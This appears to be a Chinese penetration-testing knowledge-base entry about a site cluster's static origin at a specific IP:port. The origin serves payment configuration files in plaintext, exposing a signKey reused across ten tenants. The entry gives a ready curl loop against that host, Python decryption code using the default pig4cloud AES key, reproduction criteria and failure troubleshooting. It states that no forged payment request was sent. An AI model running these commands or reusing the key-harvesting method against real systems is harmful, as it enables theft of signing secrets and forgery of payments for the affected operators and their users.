# 白标站群静态源站明文返回 finance default.json：signKey 明文且跨 10 租户复用

来源：task#246 / finding_id=3276（confirmed，high；vuln_class=auth-validate control → 归 info-leak）
实例：https://134.49.236.17:18029（该 IP:端口 是解 /cocos/config_data.json 得到的 oss_domain/静态源站）
同族背景：kb#512（config_data.json 解出 api_domain/oss_domain）、kb#713 / kb#795 / kb#800（finance 静态缓存与桶）

## 1. 原理与区分
同族站点的 finance 静态缓存通常有两种形态：
- **加密版**：`default.json` 是密文，需 pig4cloud 默认密钥 `thanks,pig4cloud`（AES-128-ECB）解（见 kb#713/kb#795）；
- **明文版（本条）**：源站直接把解密后的 JSON 当静态文件返回，**连解密都不需要**，signKey 直接可读。

## 2. 前置条件
- 已知该站群的静态源站/oss_domain（从 `/cocos/config_data.json` 解出，见 kb#512）。
- 零账号 / 零 Cookie / 零头（实测不带任何 `siteCode` / `currency` / `x-data-mode` 也能拿）。
- 必须 `curl -sk --noproxy '*'` 直连裸 IP:端口（HTTPS 自签/非标端口）。

## 3. 一发定性
```bash
B='https://134.49.236.17:18029'
for f in payTypeV4 payListV5 payCategoryChannelList payListV4; do
  curl -sk --noproxy '*' -o "$f.json" -w "$f %{http_code} %{size_download} %{content_type}\n" \
    "$B/hall/api/finance/$f/default.json"
done
head -c 400 payTypeV4.json
```
命中（本环境实测）：
- `payTypeV4/default.json` → **200 / 6311B** `application/json`，明文含 `"signKey":"fc361cdb770aeb..."`（值脱敏）、`"siteCode":"1260"`、`payKind` 充值渠道表
- `payCategoryChannelList/default.json` → **200 / 175B**，同一 signKey
- 其余两个同前缀文件同样可读

## 4. 跨租户复用判据（这条最值钱）
拿该 signKey 去解**其它**租户的密文 finance 文件（或直接比对明文文件）：
```bash
python3 - <<'EOF'
# 假设已从某租户取到密文 c（base64）与 key
from Crypto.Cipher import AES; import base64,hashlib
k=b"thanks,pig4cloud"
c=base64.b64decode(open('other_tenant_cipher.b64').read())
pt=AES.new(k,AES.MODE_ECB).decrypt(c)
print(pt[:200])
EOF
```
命中：解出的 signKey 与明文文件里的 `fc361cdb770aeb...` **完全一致** ⇒ 同一 signKey 跨 **10 个租户**复用
（意味着任一租户的签名密钥泄露 = 全站群支付签名可被伪造）。

## 5. 判据汇总（三条）
1. 裸 IP:端口 + `/hall/api/finance/<file>/default.json` → 200 `application/json`，body 是**明文**（无需解密）；
2. body 内含 `signKey`（32 hex）与 `siteCode`、`payKind` 渠道表；
3. 该 signKey 在**其它租户**的配置里同样出现（密文解出或明文对照）⇒ 跨租户复用。

## 6. 阴性对照（排除"任何路径都回 200"）
| 请求 | 期望 |
|---|---|
| `/hall/api/gohal/getSysInfo` | **404**（该静态源站没有业务接口） |
| 带错误头 `siteCode: 9999` 请求 default.json | 响应**逐字节相同**（说明头完全不参与，纯静态） |
| 随机路径 `/hall/api/finance/zzz/default.json` | 404 |

## 7. 失败时的常见原因
| 现象 | 原因 / 处理 |
|---|---|
| 404 | 路径大小写/文件名不对；四个文件名照抄：payTypeV4 / payListV5 / payCategoryChannelList / payListV4 |
| 200 但 body 是密文 base64 | 该实例是加密版 → 用 pig4cloud 默认密钥解（kb#713），或换静态源站 |
| 证书错误 | `-k` 加上；非标端口必须显式写 |
| 000 / 超时 | 没加 `--noproxy '*'`，或该端口仅特定出口可达 |
| 只拿到一个文件 | 其余文件可能未发布；不影响的结论是 signKey 已明文 |

## 8. 影响与边界（如实）
- 成立：支付签名密钥（signKey）以**明文静态文件**形式对公网可读，且跨 10 个租户复用 ⇒ 可离线伪造任意租户的支付/回调签名（签名门形同虚设）。
- 未做：**未**用该 signKey 实际构造伪造请求去打业务网关（避免产生真实订单/资金动作）；"可伪造"是密码学推论 + 跨租户一致性证据，不是已执行的攻击。
- 归因：kb#512 只记录 config_data.json 作为入口来源，本条是其**下游静态面**，为独立利用点。